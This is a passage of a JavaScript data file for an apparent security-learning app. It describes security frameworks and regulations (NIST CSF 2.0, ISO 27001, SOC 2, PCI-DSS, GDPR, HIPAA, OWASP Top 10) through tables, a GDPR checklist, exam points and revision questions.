              { id: "gov", title: "NIST CSF 2.0", subtitle: "Risk Lifecycle", items: ["Govern & Identify", "Protect & Detect", "Respond & Recover"], tone: "accent" },
              { id: "iso", title: "ISO 27001 / SOC 2", subtitle: "Certifiable Governance", items: ["ISMS Controls", "Independent Audits"], tone: "success" },
              { id: "reg", title: "PCI-DSS / GDPR / HIPAA", subtitle: "Legal & Sector Rules", items: ["Cardholder Security", "72h Breach Notify (GDPR)"], tone: "warn" },
              { id: "owasp", title: "OWASP Top 10", subtitle: "AppSec Standard", items: ["A01 Broken Access", "A03 Injection (SQLi/XSS)"], tone: "neutral" }
            ],
            links: [
              { from: "gov", to: "iso", label: "Structures" },
              { from: "iso", to: "reg", label: "Evidences" },
              { from: "owasp", to: "gov", label: "Secures Code" }
            ]
          },
          components: [
            { label: "NIST CSF 2.0", desc: "Operational lifecycle mapping security capabilities from Identify through Recover." },
            { label: "ISO 27001 & SOC 2", desc: "Management system certifications proving sustained governance to customers." },
            { label: "PCI-DSS & GDPR", desc: "Domain-specific mandates for cardholder security and personal data privacy." }
          ],
          walkthroughSteps: [
            "Use **NIST CSF** and **OWASP Top 10** as engineering blueprints to harden infrastructure and application code.",
            "Organize policies, risk registers, and evidence under **ISO 27001 / SOC 2** for independent verification.",
            "Layer mandatory legal/sector obligations (**PCI-DSS** for cards, **GDPR/HIPAA** for personal/health data) including breach reporting SLAs."
          ]
        },
        examples: [
          {
            title: "GDPR Data Minimization & Breach Reporting Checklist",
            description: "Key engineering obligations derived from privacy regulations.",
            language: "text",
            code: "1. Collect only strictly necessary PII (Data Minimization)\n2. Support user export & erasure ('Right to be Forgotten' / DELETE cascade)\n3. Encrypt PII at rest + in transit; pseudonymize analytics logs\n4. Notify supervisory authority within 72 hours of a confirmed personal data breach",
            output: "Reduces both breach blast radius and statutory GDPR penalty risk"
          }
        ],
        comparisonTable: {
          title: "Key Security Standards & Regulations",
          headers: ["Standard / Law", "Type", "Primary Scope", "Key Signature Feature"],
          rows: [
            ["ISO/IEC 27001", "Certifiable Standard", "Enterprise ISMS", "Plan-Do-Check-Act + Annex A"],
            ["NIST CSF 2.0", "Risk Framework", "All Critical Infra / Org", "Govern, Identify, Protect, Detect, Respond, Recover"],
            ["OWASP Top 10", "AppSec Awareness List", "Web / API Applications", "Broken Access Control, Crypto Failures, Injection"],
            ["PCI-DSS", "Industry Mandate", "Payment Card Data (PAN)", "Network isolation, encryption, quarterly ASV scans"],
            ["GDPR", "Legal Regulation (EU)", "EU Resident Personal Data", "Consent, erasure right, 72h breach notice"]
          ]
        },
        complexity: {
          notes: "Implementing one unified control framework (e.g., ISO 27001 mapped to SOC 2 & NIST) avoids duplicate audit work."
        },
        prosCons: {
          advantages: [
            "Provides a shared language between engineers, executives, auditors, and regulators",
            "Reduces vendor-review friction via standardized SOC 2 / ISO 27001 reports"
          ],
          disadvantages: [
            "Treating frameworks as paperwork checkboxes rather than living engineering controls wastes time"
          ],
          useCases: [
            "Building a startup's first security roadmap (OWASP + NIST CSF -> SOC 2 -> ISO 27001)"
          ]
        },
        examPoints: [
          "**ISO 27001** = international certifiable ISMS standard; **NIST CSF** = risk-based cybersecurity framework (Govern, Identify, Protect, Detect, Respond, Recover).",
          "**PCI-DSS** governs payment/credit card data; **HIPAA** governs US healthcare ePHI; **GDPR** governs EU personal data privacy (72-hour breach notification).",
          "**OWASP Top 10** ranks critical application flaws (with **Broken Access Control** at #1)."
        ],
        relatedConceptIds: ["sec-security-auditing", "sec-incident-response", "sec-fundamentals"],
        quickRevision: [
          {
            id: "qr-std-1",
            type: "Comparison",
            question: "Which standard governs credit card payment security versus EU personal data privacy?",
            answer: "PCI-DSS governs credit cardholder data; GDPR governs EU personal data privacy.",
            explanation: "PCI-DSS is a payment-card industry mandate requiring segmentation and encryption, while GDPR is EU law enforcing consent, erasure, and 72-hour breach reporting."
          },
          {
            id: "qr-std-2",
            type: "Technical",
            question: "List the 6 core functions of the NIST Cybersecurity Framework (CSF 2.0).",
            answer: "Govern, Identify, Protect, Detect, Respond, Recover.",
            explanation: "CSF 2.0 elevated 'Govern' alongside the classic five functions (Identify, Protect, Detect, Respond, Recover)."
          }
        ]
      }
    ]
  }
];
